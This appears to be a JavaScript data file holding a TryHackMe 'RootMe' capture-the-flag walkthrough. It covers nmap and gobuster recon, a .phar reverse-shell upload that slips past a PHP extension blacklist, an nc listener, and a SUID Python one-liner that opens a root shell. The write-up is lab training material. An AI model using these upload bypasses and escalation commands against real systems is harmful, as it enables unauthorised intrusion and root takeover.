// RootMe (TryHackMe). Both flags are masked in text; no screenshot shows a flag. IPs are left as they were.
import { term, fig, why, step, flag } from "../helpers.mjs";

const KR = {};                                                                                                      // my machine
const S = { who: "shell", user: "www-data", host: "ip-10-49-139-110", cwd: "/", title: "reverse shell — www-data@ip-10-49-139-110" }; // reverse shell

export default {
  slug: "rootme",
  title: "RootMe",
  platform: "TryHackMe",
  diff: "easy",
  os: "Linux",
  date: "2026-12-14",
  room: "https://tryhackme.com/room/rrootme",
  tools: ["nmap", "gobuster", "revshells.com", "netcat", "GTFOBins"],
  tags: ["file-upload", "php", "phar", "reverse-shell", "suid", "python", "gtfobins", "gobuster"],
  path: ["nmap (SSH on 22, Apache on 80)", "gobuster finds a hidden upload page", ".php blocked, .phar accepted", "shell as www-data", "SUID binary + GTFOBins", "root shell"],
  summary: "RootMe is an easy Linux box with SSH and an Apache web server. Directory brute forcing finds a hidden upload page that blocks PHP files by their extension only. I rename a PHP reverse shell to .phar, upload it, run it and get a shell as www-data. A misconfigured SUID binary then gives me a root shell with a one-line command from GTFOBins.",
  description: "TryHackMe RootMe walkthrough: gobuster finds a hidden upload page, a .phar reverse shell gets past the PHP extension filter, and a SUID binary from GTFOBins gives a root shell.",
  banner: "/images/rootme/thumb.webp",
  sections: [
    { id: "recon", h: "Recon: map of the box", body:
      step(1, "Scan the target",
        "<p>I add <code>rootme.thm</code> to <code>/etc/hosts</code>, then run a version and default-script scan.</p>" +
        term({ ...KR, cmds: ["nmap -sVC -Pn -T4 rootme.thm"], mark: ["22/tcp open", "80/tcp open"], out:
`Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-14 03:33 +0300
Nmap scan report for rootme.thm (10.49.139.110)
Host is up (0.063s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 e0:4b:e8:10:7d:05:96:c5:2b:6d:be:93:b6:9e:30:eb (RSA)
|   256 2d:f5:ed:48:8f:fe:45:92:23:3f:8f:76:0a:3a:51:fb (ECDSA)
|_  256 19:ef:9c:6f:54:83:3d:00:79:52:bc:80:04:95:9d:d4 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-title: HackIT - Home
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel` }) +
        "<p>Two services: SSH on 22 and Apache on 80. I have no credentials for SSH, so the web server is the way in.</p>") +

      step(2, "Open the website",
        fig("/images/rootme/home.webp", "The home page is only a banner with no links or forms.") +
        "<p>Nothing to click here, so I look for hidden directories next.</p>")
    },

    { id: "q1", h: "Q1-Q3. Scan questions", body:
      "<p><b>Q1. Scan the machine, how many ports are open?</b> Count the open rows in the recon scan.</p>" +
      "<p><b>Q2. What version of Apache is running?</b> The version on the port 80 row of the recon scan.</p>" +
      "<p><b>Q3. What service is running on port 22?</b> The SERVICE column of the port 22 row.</p>"
    },

    { id: "q4", h: "Q4-Q5. Find directories with GoBuster, what is the hidden directory?", body:
      step(1, "Brute force directories",
        term({ ...KR, cmds: ["gobuster dir -u http://rootme.thm -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"], mark: ["uploads ", "panel "], out:
`===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) &amp; Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://rootme.thm
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
...
===============================================================
uploads              (Status: 301) [Size: 310] [--&gt; http://rootme.thm/uploads/]
css                  (Status: 301) [Size: 306] [--&gt; http://rootme.thm/css/]
js                   (Status: 301) [Size: 305] [--&gt; http://rootme.thm/js/]
panel                (Status: 301) [Size: 308] [--&gt; http://rootme.thm/panel/]
Progress: 23725 / 220559 (10.76%)` }) +
        "<p><code>css</code> and <code>js</code> are normal site folders. <code>uploads</code> is probably where uploaded files end up, and the last marked line is the hidden directory. I stop the scan here.</p>")
    },

    { id: "q6", h: "Q6. Find a form to upload and get a reverse shell (user.txt)", body:
      step(1, "Make a reverse shell",
        "<p>On revshells.com I pick PHP PentestMonkey, set my VPN IP and port <code>4444</code>, and save the code as <code>revershell.php</code>.</p>" +
        fig("/images/rootme/revshells.webp", "PentestMonkey PHP shell with my VPN IP and port 4444.")) +

      step(2, "Upload the .php file (blocked)",
        "<p>The hidden directory is an upload form. Uploading <code>revershell.php</code> fails.</p>" +
        fig("/images/rootme/upload-blocked.webp", "&quot;PHP não é permitido!&quot; is Portuguese for &quot;PHP is not allowed!&quot;.") +
        "<p>The form checks the file extension, so another extension that Apache still runs as PHP may pass.</p>") +

      step(3, "Find other PHP extensions",
        fig("/images/rootme/extensions.webp", "PayloadsAllTheThings extensions.lst: extensions that can run as PHP.") +
        "<p>I pick <code>.phar</code> from this list.</p>") +

      step(4, "Rename the shell",
        term({ ...KR, cmds: [{ c: "ls", out: "revershell.php" }, "mv revershell.php revershell.phar"] }) +
        "<p>Only the name changes; the PHP code inside stays the same.</p>") +

      step(5, "Upload the .phar file",
        fig("/images/rootme/upload-ok.webp", "Upload accepted: &quot;O arquivo foi upado com sucesso!&quot; means &quot;The file was uploaded successfully!&quot;.") +
        why("The form uses a blacklist: it blocks <code>.php</code> but not every extension PHP can run under. On Ubuntu, Apache's PHP config sends files ending in <code>.php</code>, <code>.phar</code> and <code>.phtml</code> to the PHP engine. So the form accepts <code>revershell.phar</code> as a harmless file, and Apache executes it as PHP when it is requested.")) +

      step(6, "Trigger the shell",
        "<p>First I start the listener from the next step. Then I open <code>/uploads/</code> and click <code>revershell.phar</code>.</p>" +
        fig("/images/rootme/uploads-index.webp", "My file in /uploads/. Clicking it makes Apache run the PHP code.")) +

      step(7, "Catch the shell",
        term({ ...KR, title: "nc — listener on 4444", cmds: ["nc -lvnp 4444"], mark: ["connect to", 11], out:
`listening on [any] 4444 ...
connect to [192.168.137.189] from (UNKNOWN) [10.49.139.110] 45296
Linux ip-10-49-139-110 5.15.0-139-generic #149~20.04.1-Ubuntu SMP Wed Apr 16 08:29:56 UTC 2025 x86_64 x86_64 x86_64 GNU/Linux
 00:49:51 up 18 min,  0 users,  load average: 0.01, 0.03, 0.04
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
uid=33(www-data) gid=33(www-data) groups=33(www-data)
bash: cannot set terminal process group (799): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ip-10-49-139-110:/$ whoami
www-data` }) +
        "<p>The target connects back and I have a shell as <code>www-data</code>, the web server user.</p>") +

      step(8, "Find and read user.txt",
        term({ ...S, mark: ["/var/www/user.txt"], cmds: [{ c: "find / -type f -name user.txt 2&gt;/dev/null", out: "/var/www/user.txt" }, { c: "cat /var/www/user.txt", out: flag() }] }) +
        "<p>The flag is not in a home folder. <code>find /</code> searches the whole disk and <code>2&gt;/dev/null</code> hides the permission errors.</p>")
    },

    { id: "q7", h: "Q7. Search for files with SUID permission, which file is weird?", body:
      step(1, "Find SUID files",
        term({ ...S, mark: ["/usr/bin/python2.7"], cmds: [{ c: "find / -perm 4000 2&gt;/dev/null" }, { c: "find / -perm -4000 2&gt;/dev/null", out:
`/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/snapd/snap-confine
/usr/lib/x86_64-linux-gnu/lxc/lxc-user-nic
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/bin/newuidmap
/usr/bin/newgidmap
/usr/bin/chsh
/usr/bin/python2.7
/usr/bin/at
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/pkexec
/snap/core/8268/bin/mount
...` }] }) +
        "<p>My first try without the dash returns nothing: <code>-perm 4000</code> matches only files whose mode is exactly 4000. <code>-perm -4000</code> matches any file with the SUID bit set. The marked file is the odd one: a language interpreter has no reason to run as root.</p>")
    },

    { id: "q8", h: "Q8-Q9. Find a form to escalate your privileges, root.txt", body:
      step(1, "Look up the binary on GTFOBins",
        fig("/images/rootme/gtfobins.webp", "GTFOBins SUID entry: start sh with -p from Python.") +
        "<p>GTFOBins gives a one-line way to get a shell from this binary when it has the SUID bit.</p>") +

      step(2, "Get root and read root.txt",
        term({ ...S, title: "reverse shell — www-data -&gt; root", mark: [3], cmds: [
          { c: `python -c 'import os; os.execl("/bin/sh", "sh", "-p")'` },
          { c: "whoami", prompt: "", out: "root" },
          { c: "cat /root/root.txt", prompt: "", out: flag() }] }) +
        "<p><code>whoami</code> prints <code>root</code>. The new <code>sh</code> shows no prompt, so the lines after the first one have none.</p>" +
        why("SUID makes a program run with the rights of its owner, here root, no matter who starts it. <code>os.execl</code> replaces the Python process with <code>/bin/sh</code> and keeps those rights. The <code>-p</code> flag tells sh not to drop them; without it, sh falls back to my real user, www-data."))
    }
  ]
};
